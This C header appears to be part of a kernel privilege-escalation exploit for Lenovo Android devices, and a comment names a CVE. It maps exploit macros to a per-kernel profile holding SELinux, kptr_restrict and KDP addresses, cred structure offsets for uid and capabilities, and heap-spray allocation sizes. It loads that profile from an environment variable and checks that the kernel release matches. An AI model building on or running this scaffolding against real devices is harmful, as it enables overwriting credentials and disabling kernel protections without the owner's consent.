#ifndef LENOVO_RUNTIME_H
#define LENOVO_RUNTIME_H
#include <sys/utsname.h>
#include "lenovo_profile.h"

/* Map legacy macro names to the runtime-selected profile. */
#define SITE_SLIDE_INPUT   (g_prof.site_slide_input)
#define SITE_CRED          (g_prof.site_cred)
#define SITE_PARANOID      (g_prof.site_paranoid)
#define ADDR_SELINUX_STATE (g_prof.addr_selinux_state)
#define ADDR_KPTR_RESTRICT (g_prof.addr_kptr_restrict)
#define ADDR_KDP_ENABLE    (g_prof.addr_kdp_enable)
#define ADDR_CREDS_HASH    (g_prof.addr_creds_hash)
#define INPUT_DEV_REQ      (g_prof.input_dev_req)
#define INPUT_DEV_ALLOC    (g_prof.input_dev_alloc)
#define CRED_REQ           (g_prof.cred_req)
#define CRED_ALLOC         (g_prof.cred_alloc)
#define SIGNAL_STRUCT_SIZE (g_prof.signal_struct_size)
#define DEV_EVBIT          (g_prof.dev_evbit)
#define DEV_SWBIT          (g_prof.dev_swbit)
#define DEV_SWSTATE        (g_prof.dev_swstate)
#define DEV_NUM            (g_prof.dev_num)
#define DEV_MAX            (g_prof.dev_max)
#define DEV_VALS           (g_prof.dev_vals)
#define CRED_UID           (g_prof.cred_uid)
#define CRED_EUID          (g_prof.cred_euid)
#define CRED_FSUID         (g_prof.cred_fsuid)
#define CRED_CAP_INH       (g_prof.cred_cap_inh)
#define CRED_CAP_PRM       (g_prof.cred_cap_prm)
#define CRED_CAP_EFF       (g_prof.cred_cap_eff)
#define CRED_CAP_BSET      (g_prof.cred_cap_bset)
#define CRED_CAP_AMB       (g_prof.cred_cap_amb)

/*
 * Load the profile once per translation unit.  If CVE_PROFILE or
 * CVE99491_PROFILE is set, that file is the only candidate.  There are no
 * compiled defaults: without a valid profile g_prof stays zeroed and the
 * exploit refuses to run.
 */
static inline void lenovo_profile_init(void) {
    static int inited = 0;
    const char *explicit_path;

    if (inited) return;
    inited = 1;
    memset(&g_prof, 0, sizeof(g_prof));
    explicit_path = getenv("CVE_PROFILE");
    if (!explicit_path || !*explicit_path)
        explicit_path = getenv("CVE99491_PROFILE");
    if (explicit_path && *explicit_path) {
        if (lenovo_profile_load(explicit_path) == 0) {
            printf("[*] profile loaded: %s\n", explicit_path);
            printf("[*] profile release: %s\n", g_prof.release);
        } else {
            memset(&g_prof, 0, sizeof(g_prof));
            printf("[!] profile failed to load: %s\n", explicit_path);
        }
    } else {
        printf("[!] no profile (CVE_PROFILE not set)\n");
    }
}

/* Refuse unless a complete profile was loaded for this exact kernel. */
static inline int lenovo_profile_check_kernel(void) {
    struct utsname u;

    lenovo_profile_init();
    if (!g_prof.release[0] || !lenovo_profile_complete()) {
        printf("[-] no kernel profile loaded\n");
        return -1;
    }
    if (uname(&u) != 0) {
        printf("[-] uname failed\n");
        return -1;
    }
    if (strcmp(u.release, g_prof.release) != 0) {
        printf("[-] unsupported kernel: %s (profile %s)\n", u.release,
               g_prof.release);
        return -1;
    }
    return 0;
}
#endif
